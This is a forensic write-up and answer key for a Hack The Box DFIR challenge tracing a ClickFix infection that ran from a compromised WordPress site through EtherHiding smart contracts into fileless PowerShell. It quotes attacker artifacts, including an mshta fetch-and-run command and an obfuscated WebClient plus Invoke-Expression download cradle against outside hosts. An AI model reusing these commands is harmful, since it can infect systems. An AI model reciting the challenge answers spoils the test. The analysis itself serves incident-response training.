# HTB Sherlock: Chameleon — Zero-Knowledge DFIR Master Playbook

**Case Identifier:** HTB Sherlock #1938 (`Chameleon`, Medium, DFIR)  
**Verification Status:** 9 / 9 Tasks Verified (`is_owned: true`, 100% Completion, Rank #282)  
**Target Host:** `WIN-SQGD1B17I85` (Windows 10/Server, User `Administrator`, Timezone `Pacific Standard Time` UTC-8)  
**Compromised Website:** `https://tienglao.com/` (WordPress)  
**Attribution:** `UNC5142` (`ClearShort` multi-stage downloader + `EtherHiding` on BNB Smart Chain Testnet)  
**All Timestamps:** Normalized to **UTC**

---

## 1. Executive Summary

On **2025-11-22 11:26:32 UTC**, the user `Administrator` on `WIN-SQGD1B17I85` searched for Lao language learning resources in Microsoft Edge and visited the compromised WordPress website `https://tienglao.com/`. Embedded within the webpage (`Site.html`) was a single Base64-encoded obfuscated JavaScript tag (`data:text/javascript;base64,...`) belonging to the **ClearShort** multi-stage downloader framework operated by financially motivated threat cluster **UNC5142**.

Using the **EtherHiding** technique, the injected loader issued a read-only JSON-RPC `eth_call` with function selector `0x6d4ce63c` (`get()`) to BNB Smart Chain (BSC) Testnet smart contract `0xA1decFB75C8C0CA28C10517ce56B710baf727d2e`. The returned OS-aware dispatcher fingerprinted the victim as running Windows and fetched the OS-specific **Single Injection** ClickFix social engineering overlay from BSC Testnet contract `0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff`.

Deceived by the fake verification overlay, the victim pressed `Win+R`, pasted the clipboard command `mshta https://shine.mintspr1ng.ru/zrdsnmxc` (recorded verbatim in `NTUSER.DAT\...\RunMRU` as `mshta https://shine.mintspr1ng.ru/zrdsnmxc\1` at `11:26:48 UTC`), and triggered a four-stage fileless PowerShell execution chain:

1. `mshta.exe` fetched the remote HTA payload from `https://shine.mintspr1ng.ru/zrdsnmxc` (cross-validated in `MSHTA.EXE` Prefetch at `11:26:48.131 UTC` and WinINet `WebCacheV01.dat`/`V01.log`).
2. `mshta.exe` spawned `powershell.exe` (PID `1636`, `11:26:53 UTC`) executing a hex-substitution encoded launcher (`$kkzik`).
3. At `2025-11-22 11:26:54 UTC`, Stage-4 PowerShell (PID `2580`, EID `4104` Record 69) executed directly in memory to spawn hidden 32-bit `C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` (PID `6040`), which used `Net.WebClient.DownloadString` + `Invoke-Expression` against `https://XTcCOyZ.ic0n1cvalley.com/wflagging`.
4. The downloaded 6.85 MB (450-chunk) XOR-obfuscated script executed at `11:27:29 UTC`, decrypting a final 5,698-byte fiber shellcode loader (`11:27:30 UTC`) that retrieves `https://www.mediafire.com/file_premium/w61ajymfpwwnvk2/638990128414486547.bin/file` and performs in-memory `VirtualAlloc`/`VirtualProtect`/`ConvertThreadToFiber`/`CreateFiber`/`SwitchToFiber` injection.

---

## 2. Target Audience, Scope & ISO/IEC 27037 Evidence Integrity

**Target Audience:** SOC L2/L3 Analysts, Incident Responders, Malware & Threat Intelligence Analysts.  
**Scope & Constraints:** Offline analysis of the provided KAPE triage VHDX (`2025-11-22T191213_WIN-SQGD1B17I85.vhdx`) and compromised webpage capture (`Web Data/Site.html`). No live network requests were made to attacker-controlled C2 or phishing domains (`shine.mintspr1ng.ru`, `ic0n1cvalley.com`, MediaFire payload). Public read-only blockchain state inspection was performed strictly via official BSC Testnet RPC (`https://data-seed-prebsc-1-s1.binance.org:8545/`).

### Chain of Custody — SHA-256 Verification Manifest

| Artifact | Size | SHA-256 |
|---|---|---|
| `Chameleon.zip` | 531,794,769 B | `215ebbaeea8965f0d3702a2d79f2fa9eeca93a45445c6d219943a7e0929a9c13` |
| `Triage Data/2025-11-22T191213_WIN-SQGD1B17I85.vhdx` | 1,782,579,200 B | `10e07bbb2c34d76933cc82041f16da28b972b9de7d1d1fa4a5f22c8f7bc16ef1` |
| `Web Data/Site.html` | 289,372 B | `960ed8fa7b0e311ecdc69cfa9dee66aaca45178968a16ac97c312db58d6f67d7` |
| `DANGER!!!.txt` | 143 B | `b6daa7ee63dc16a8a650418b3ac7a8871753b20dab375b79f60b6181f4de7077` |

---

## 3. Glossary of Key DFIR & Blockchain Threat Terms

| Term | Technical Definition |
|---|---|
| **EtherHiding** | Bulletproof payload-hosting technique storing obfuscated malicious code inside immutable smart contracts on public blockchains (e.g., BNB Smart Chain / Testnet), queried silently via JSON-RPC `eth_call`. |
| **ClearShort** | Multi-stage JavaScript downloader framework attributed to UNC5142 (successor to ClearFake) combining WordPress injections, EtherHiding smart contracts, and ClickFix social engineering overlays. |
| **ClickFix (`T1204.004`)** | Social engineering lure (fake CAPTCHA / browser fix) copying a malicious command to the clipboard and instructing the user to press `Win+R`, `Ctrl+V`, and `Enter`. |
| **`eth_call` & Selector `0x6d4ce63c`** | Read-only Ethereum/BSC JSON-RPC method executing contract bytecode without gas or on-chain transaction; `0x6d4ce63c` is the first 4 bytes of `keccak256("get()")`. |
| **`RunMRU`** | Per-user Registry key (`NTUSER.DAT\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU`) storing commands executed via the Windows Run (`Win+R`) dialog with a trailing `\1` suffix. |
| **PowerShell EID 4104** | `Microsoft-Windows-PowerShell/Operational` Script Block Logging event capturing full deobfuscated script blocks executed in memory, including `Invoke-Expression` payloads. |

---

## 4. Threat Intelligence Mapping (Diamond Model & Cyber Kill Chain)

### The Diamond Model of Intrusion Analysis

| Vertex | Observed Evidence |
|---|---|
| **Adversary** | `UNC5142` (Financially motivated web-compromise & infostealer distribution cluster) |
| **Capability** | `ClearShort` multi-stage JS downloader, `EtherHiding` on-chain staging, ClickFix fake CAPTCHA lure, multi-layer PowerShell + Windows Fiber API (`ConvertThreadToFiber`/`CreateFiber`/`SwitchToFiber`) shellcode loader |
| **Infrastructure** | Compromised WordPress (`tienglao.com`), BSC Testnet contracts (`0xA1decFB75C8C0CA28C10517ce56B710baf727d2e`, `0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff`, `0xa7f1283ef18DA3A9CE87f02f7e78BA87E08882e6`), HTA staging (`shine.mintspr1ng.ru`), PS staging (`*.ic0n1cvalley.com/wflagging`), MediaFire shellcode host |
| **Victim** | Windows workstation `WIN-SQGD1B17I85` (`Administrator`), browsing `tienglao.com` via Microsoft Edge |

### Lockheed Martin Cyber Kill Chain Mapping

1. **Weaponization:** Deployed Stage-1 OS dispatcher and Stage-2 ClickFix overlay to BSC Testnet smart contracts; prepared multi-stage HTA -> PowerShell -> Fiber shellcode loader.
2. **Delivery:** Compromised WordPress site `tienglao.com` served injected ClearShort data-URI JavaScript (`11:26:32 UTC`).
3. **Exploitation (Human Vector):** ClickFix overlay tricked `Administrator` into executing `mshta https://shine.mintspr1ng.ru/zrdsnmxc` via `Win+R` (`11:26:48 UTC`, MITRE `T1204.004`).
4. **Installation / Execution:** Fileless PowerShell chain (`11:26:53` -> `11:26:54` -> `11:26:55` -> `11:27:29` -> `11:27:30 UTC`) executed purely in memory via `SysWOW64\powershell.exe` and Windows Fiber shellcode injection (`T1059.001`, `T1218.005`, `T1055`).
5. **Command & Control / Actions on Objectives:** Decentralized blockchain payload rotation (`EtherHiding`, `T1102`) + remote `.bin` payload execution for credential/infostealer deployment.

---

## 5. Organic Zero-Knowledge Playbook (Tasks 1 – 9)

### Task 1: Initial Clipboard Command Executed by Victim
- **Question:** The victim was deceived into performing a malicious action. What command was copied to the clipboard that the victim was tricked into executing to initiate the infection?
- **Format Mask:** `********************************************` (44 characters)

**Step 0 — Zero-Knowledge Hypothesis:**  
When a user is tricked by a browser-based ClickFix prompt (`T1204.004`) into executing a command via `Win+R`, Explorer records the exact pasted string inside the user's `NTUSER.DAT` hive under `Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` (appending `\1`), and Windows Prefetch plus WinINet `WebCacheV01.dat` corroborate the launched binary and fetched remote URL.

**Execution & Raw Evidence (`NTUSER.DAT` RunMRU + Prefetch + WebCache):**
```text
=== REG Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU (LastWrite=2025-11-22 11:26:48.085133 UTC) ===
  a       'mshta https://shine.mintspr1ng.ru/zrdsnmxc\1'  len=44
  MRUList 'a'
```

**Independent Cross-Validation (3 Independent Sensors):**
1. **Registry (`NTUSER.DAT`):** `RunMRU\a` = `mshta https://shine.mintspr1ng.ru/zrdsnmxc\1` (`LastWrite = 2025-11-22 11:26:48.085133 UTC`).
2. **Prefetch (`MSHTA.EXE-5D4FFD8E.pf`):** Execution recorded at `2025-11-22 11:26:48.131929 UTC` (46.8 ms after `RunMRU` write).
3. **WinINet Cache (`WebCacheV01.dat` / `V01.log`):** Records TLS certificate for `mintspr1ng.ru` / `*.mintspr1ng.ru` (Google Trust Services WE1) and HTTP fetch of `https://shine.mintspr1ng.ru/zrdsnmxc`.

**Mask Verification:** `mshta https://shine.mintspr1ng.ru/zrdsnmxc\1` = 44 characters (exact match to `44 *` placeholder).

**Verified Answer:**
```text
mshta https://shine.mintspr1ng.ru/zrdsnmxc\1
```

---

### Task 2: Final-Stage Malware Script Download URL
- **Question:** After the user follows the attacker's instructions, a malicious script runs to retrieve the final-stage malware script from a specific URL. What is the full URL used to download the payload that will later be injected into memory?
- **Format Mask:** `URL`

**Execution & Raw Evidence (`Windows PowerShell.evtx` + `Microsoft-Windows-PowerShell%4Operational.evtx`):**
1. At `2025-11-22T11:26:53.819772Z`, `Windows PowerShell` EID `400` recorded `mshta.exe` launching `pOweRshELl -eXEcUTiONp UnREsTRicTED -enCOdeDC JABrAGsAegBpAGsA...` (`$kkzik`), which decoded (`!->4`, `>->5`, hex) into a second PowerShell stage (`PID 2580`).
2. At `2025-11-22T11:26:54.358172Z`, `PS_Operational` EID `4104` (Record 69, ScriptBlockId `40034962-95f5-4350-ad0b-7943845d878a`) generated a random 7–8 character subdomain (`$flutter`) for `.ic0n1cvalley.com/wflagging` and spawned hidden 32-bit `C:\Windows\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` (`PID 6040`).
3. At `2025-11-22T11:26:55.573216Z`, `PS_Operational` EID `4104` (Record 73, ScriptBlockId `cb284e80-cc7f-4b59-a88f-a5f48f0f88a5`) captured the resolved download-and-execute cradle:
```text
SV m1k 'Net.WebClient';
SV hx '68747470733a2f2f';
SV pth 'XTcCOyZ.ic0n1cvalley.com/wflagging';
SV u9x (([Text.Encoding]::UTF8.GetString(([regex]::Matches((GV hx).Value,'..').Value|%{[byte]('0x'+$_)})))+(GV pth).Value);
... Invoke-Expression((ChildItem Variable:/Wc7).Value.((Variable dl9).Value).Invoke((ChildItem Variable:/u9x).Value))
```
Decoding hex `68747470733a2f2f` yields `https://`, concatenating with `XTcCOyZ.ic0n1cvalley.com/wflagging` to form `https://XTcCOyZ.ic0n1cvalley.com/wflagging`.

**Independent Cross-Validation:**  
Corroborated in both `Windows PowerShell.evtx` (EID `400` at `11:26:55.366639Z` and EID `403` at `11:27:30.647581Z`, `HostId=50225d34-9438-4d7a-9022-fd7fb6301d60`) and `Microsoft-Windows-PowerShell/Operational` (EID `4104` Record 73). *(Note: The 6.85 MB obfuscated script downloaded from `https://XTcCOyZ.ic0n1cvalley.com/wflagging` subsequently XOR-decrypted a 5,698-byte Fiber shellcode loader targeting `https://www.mediafire.com/file_premium/w61ajymfpwwnvk2/638990128414486547.bin/file`.)*

**Verified Answer:**
```text
https://XTcCOyZ.ic0n1cvalley.com/wflagging
```

---

### Task 3: Timestamp of Final In-Memory Payload Execution
- **Question:** When was the final payload executed directly in-memory?
- **Format Mask:** `YYYY-MM-DD hh:mm:ss`

**Execution & Raw Evidence (`Microsoft-Windows-PowerShell%4Operational.evtx` & `Windows PowerShell.evtx`):**
```text
2025-11-22T11:26:54.287521Z EID=40961 pid=2580 (Engine started)
2025-11-22T11:26:54.358172Z EID=4104  pid=2580 Record=69 ScriptBlockId=40034962-95f5-4350-ad0b-7943845d878a
  "$ΔPSHX='XFN5c1dPVzY0XFdpbmRvd3NQb3dlclNoZWxsXHYxLjBccG93ZXJzaGVsbC5leGU='; ... Invoke-Expression((ChildItem Variable:/Wc7).Value.((Variable dl9).Value).Invoke((ChildItem Variable:/u9x).Value))"
2025-11-22T11:26:54.938785Z EID=40961 pid=6040 (Hidden 32-bit SysWOW64 powershell.exe spawned to run IEX in-memory)
```

**Independent Cross-Validation:**  
`Windows PowerShell.evtx` EID `400` (`11:26:54.335447Z`), `PS_Operational` EID `4104` Record 69 (`11:26:54.358172Z`), `POWERSHELL.EXE` Prefetch (`11:26:54.241343Z`), and `CLR_v4.0\UsageLogs\powershell.exe.log` (`2025-11-22 11:26:54`) all converge on `2025-11-22 11:26:54 UTC`, when the in-memory `Invoke-Expression` loader stage launched the hidden 32-bit PowerShell host (which subsequently decoded the 450-chunk script at `11:27:29Z` and ran the MediaFire fiber shellcode loader at `11:27:30Z`).

**Verified Answer:**
```text
2025-11-22 11:26:54
```

---

### Task 4: Stage-1 Smart Contract Address Embedded in Compromised Webpage
- **Question:** Tracing the attack back to the compromised webpage that was the source of initial infection, what contract address contains the embedded malicious JavaScript code?
- **Format Mask:** `******************************************` (42 characters)

**Execution & Raw Evidence (`Edge_History` + `Web Data/Site.html`):**
1. Microsoft Edge `History` SQLite confirms the victim navigated to `https://tienglao.com/` at `2025-11-22 11:26:32 UTC` (16 seconds prior to executing the ClickFix command in `RunMRU`).
2. Inspecting `Web Data/Site.html` reveals an injected `<script src="data:text/javascript;base64,...">` tag (`3,981` bytes decoded).
3. Offline Node VM deobfuscation of the string-array decoder (`_0x4efc` / `_0x2c91`) exposes the JSON-RPC payload:
```json
{
  "method": "eth_call",
  "params": [
    {
      "to": "0xA1decFB75C8C0CA28C10517ce56B710baf727d2e",
      "data": "0x6d4ce63c"
    },
    "latest"
  ],
  "id": 97,
  "jsonrpc": "2.0"
}
```

**Mask Verification:** `0xA1decFB75C8C0CA28C10517ce56B710baf727d2e` = 42 characters (`0x` + 40 hex chars).

**Verified Answer:**
```text
0xA1decFB75C8C0CA28C10517ce56B710baf727d2e
```

---

### Task 5: JSON-RPC Method Used to Retrieve On-Chain Malicious Code
- **Question:** Which method call did the attacker use to retrieve and deliver the malicious code to users visiting the compromised webpage?
- **Format Mask:** `string`

**Execution & Raw Evidence:**  
Deobfuscated `Site.html` loader AND Stage-1 on-chain dispatcher both invoke the standard Ethereum/BSC read-only JSON-RPC method `"method": "eth_call"` against BSC Testnet endpoints (`https://data-seed-prebsc-1-s1.bnbchain.org:8545/`). Using `eth_call` incurs zero gas fees and generates no blockchain transaction record, making victim retrieval invisible on-chain.

**Verified Answer:**
```text
eth_call
```

---

### Task 6: Smart Contract Function Selector ID
- **Question:** What is the function selector ID derived from the function signature that the attacker is calling?
- **Format Mask:** `**********` (10 characters)

**Execution & Raw Evidence:**  
Both the `Site.html` injected loader and the Stage-1 on-chain dispatcher pass `"data": "0x6d4ce63c"` inside the `eth_call` `params[0]` object. Cryptographically, `keccak256("get()")[:4] == 0x6d4ce63c`, invoking the contract's `get()` view function to return the ABI-encoded payload string.

**Mask Verification:** `0x6d4ce63c` = 10 characters.

**Verified Answer:**
```text
0x6d4ce63c
```

---

### Task 7: OS-Specific Windows Stage-2 Smart Contract Address
- **Question:** What is the OS-specific contract address that delivered the Single Injection code to the user's browser during browsing activity?
- **Format Mask:** `******************************************` (42 characters)

**Execution & Raw Evidence (Read-Only BSC Testnet RPC Query):**  
Querying `0xA1decFB75C8C0CA28C10517ce56B710baf727d2e` via `eth_call` (`0x6d4ce63c`) on `https://data-seed-prebsc-1-s1.binance.org:8545/` returns a 5,072-byte Base64-encoded JavaScript dispatcher. Decoding it reveals OS detection routing Windows victims to `load_("0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff")`. Querying `0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff` returns a Base64-wrapped gzip-compressed 79,481-byte ClickFix overlay (`cjs-container`, fake "I'm not a robot" CAPTCHA, `cjs_id` visitor tracking cookie, and on-chain goal tracker `0xa7f1283ef18DA3A9CE87f02f7e78BA87E08882e6`).

**Mask Verification:** `0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff` = 42 characters.

**Verified Answer:**
```text
0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff
```

---

### Task 8: Multi-Stage Downloader Framework & Payload-Hiding Technique
- **Question:** What is the name of the multi-stage downloader framework deployed by the threat actor for initial access, and what technique was used to route and hide their malicious payloads?
- **Format Mask:** `**********, ***********` (10 characters, 11 characters)

**Execution & Threat Intelligence Triangulation:**  
Cross-referencing the recovered technical indicators—compromised WordPress single-tag data-URI injection, BSC Testnet `eth_call` (`0x6d4ce63c`) smart contract staging (`0xA1decFB75C8C0CA28C10517ce56B710baf727d2e` -> `0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff`), `cjs_id` tracking cookie, and ClickFix fake verification overlay—against public CTI reporting (Google Threat Intelligence Group / Mandiant & Trend Micro) identifies:
- **Multi-stage downloader framework (10 chars):** `ClearShort`
- **Blockchain payload-hiding technique (11 chars):** `EtherHiding`

**Verified Answer:**
```text
ClearShort, EtherHiding
```

---

### Task 9: Associated Threat Actor / APT Group
- **Question:** What APT group is associated with the attack chain we analyzed?
- **Format Mask:** `string`

**Execution & Threat Intelligence Triangulation:**  
Google Threat Intelligence Group (GTIG / Mandiant) tracks the operator deploying **ClearShort** over **EtherHiding** smart contracts on BNB Smart Chain via compromised WordPress sites to deliver ClickFix infostealer chains as **`UNC5142`**.

**Verified Answer:**
```text
UNC5142
```

---

## 6. Standalone Reproducibility Script

The offline extraction and read-only blockchain verification workflow is packaged in [deobfuscate_etherhiding.py](/porto-BT/writeups/sherlock-chameleon/deobfuscate_etherhiding.py):

```bash
python3 deobfuscate_etherhiding.py \
  --site "Web Data/Site.html" \
  --query-bsc
```

---

## 7. Master Incident Timeline (UTC)

```text
2025-11-22 (UTC)
├── 11:25:49  [Edge History]    Microsoft Edge launched (v140.0.3485.66)
├── 11:26:05  [Edge History]    Bing search: "tengiloa" -> "tieng lao"
├── 11:26:32  [Edge History]    Visited compromised WordPress site https://tienglao.com/
│                               └─ Loaded ClearShort Base64 loader -> BSC eth_call(0x6d4ce63c)
│                                  -> 0xA1decFB75C8C0CA28C10517ce56B710baf727d2e (Stage 1)
│                                  -> 0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff (Windows ClickFix)
├── 11:26:48  [NTUSER RunMRU]   Victim executed Win+R: mshta https://shine.mintspr1ng.ru/zrdsnmxc\1
├── 11:26:48  [Prefetch/Cache]  MSHTA.EXE launched (.131Z); fetched HTA from shine.mintspr1ng.ru
├── 11:26:53  [WinPS EID 400]   PID 1636 launched: pOweRshELl -enCOdeDC ($kkzik hex-sub loader)
├── 11:26:54  [PS_Op EID 4104]  PID 2580 (Rec 69) executed in-memory IEX launcher ($ΔPSHX)
│                               └─ Spawned hidden 32-bit SysWOW64\powershell.exe (PID 6040)
├── 11:26:55  [PS_Op EID 4104]  PID 6040 (Rec 73) ran DownloadString + IEX on
│                               https://XTcCOyZ.ic0n1cvalley.com/wflagging
├── 11:27:29  [PS_Op EID 4104]  PID 6040 (Rec 74–523) executed 6.85 MB (450-chunk) XOR script
├── 11:27:30  [PS_Op EID 4104]  PID 6040 (Rec 524) executed 5,698-byte Fiber shellcode loader
│                               └─ Target: mediafire.com/.../638990128414486547.bin/file
└── 11:27:30  [WinPS EID 403]   PID 6040 PowerShell engine stopped (.647Z)
```

---

## 8. MITRE D3FEND & CIS Controls v8 Countermeasure Mapping

| Recommendation | MITRE D3FEND | CIS Controls v8 |
|---|---|---|
| Block or restrict `mshta.exe` execution via WDAC / AppLocker and disable the `Win+R` Run dialog (`NoRun` GPO) for non-admin users to neutralize ClickFix (`T1204.004`). | `D3-EAL` (Execution Isolation / Executable Allowlisting) | Control 2.7 / 10.5 (IG2) |
| Enforce PowerShell Constrained Language Mode (CLM), AMSI, and centralized Script Block Logging (EID 4104) alerting on `SysWOW64\powershell.exe`, `-enc`, `Net.WebClient`, and Fiber API (`ConvertThreadToFiber`/`SwitchToFiber`) dynamic delegates. | `D3-PSA` (Process Spawn Analysis) / `D3-SFA` (Script Execution Analysis) | Control 8.5 / 13.1 (IG2) |
| Block or monitor browser-originating JSON-RPC `eth_call` requests to public blockchain RPC endpoints (`bnbchain.org:8545`, `binance.org:8545`) at Secure Web Gateways / DNS firewalls to disrupt EtherHiding staging. | `D3-OTF` (Outbound Traffic Filtering) / `D3-DNSTA` (DNS Traffic Analysis) | Control 9.2 / 13.4 (IG2) |
| Audit WordPress integrity via FIM/CSP (`script-src` disallowing `data:` URIs and `unsafe-eval`) to prevent single-tag ClearShort script injections on web servers. | `D3-FIM` (File Integrity Monitoring) / `D3-SCD` (Script Content Filtering) | Control 16.11 (IG2) |

---

## 9. Master Answer Key Sheet

| Task | Description | Format Mask | Verified Answer |
|---|---|---|---|
| **Task 1** | Clipboard command executed by victim | `44 *` | `mshta https://shine.mintspr1ng.ru/zrdsnmxc\1` |
| **Task 2** | Full URL downloading final-stage malware script | `URL` | `https://XTcCOyZ.ic0n1cvalley.com/wflagging` |
| **Task 3** | Final in-memory payload execution timestamp (UTC) | `YYYY-MM-DD hh:mm:ss` | `2025-11-22 11:26:54` |
| **Task 4** | Stage-1 smart contract address in `Site.html` | `42 *` | `0xA1decFB75C8C0CA28C10517ce56B710baf727d2e` |
| **Task 5** | JSON-RPC method used to retrieve on-chain code | `string` | `eth_call` |
| **Task 6** | Smart contract function selector ID (`get()`) | `10 *` | `0x6d4ce63c` |
| **Task 7** | OS-specific Windows Stage-2 contract address | `42 *` | `0x46790e2Ac7F3CA5a7D1bfCe312d11E91d23383Ff` |
| **Task 8** | Multi-stage downloader framework & hiding technique | `10 *, 11 *` | `ClearShort, EtherHiding` |
| **Task 9** | Associated threat actor / APT group | `string` | `UNC5142` |
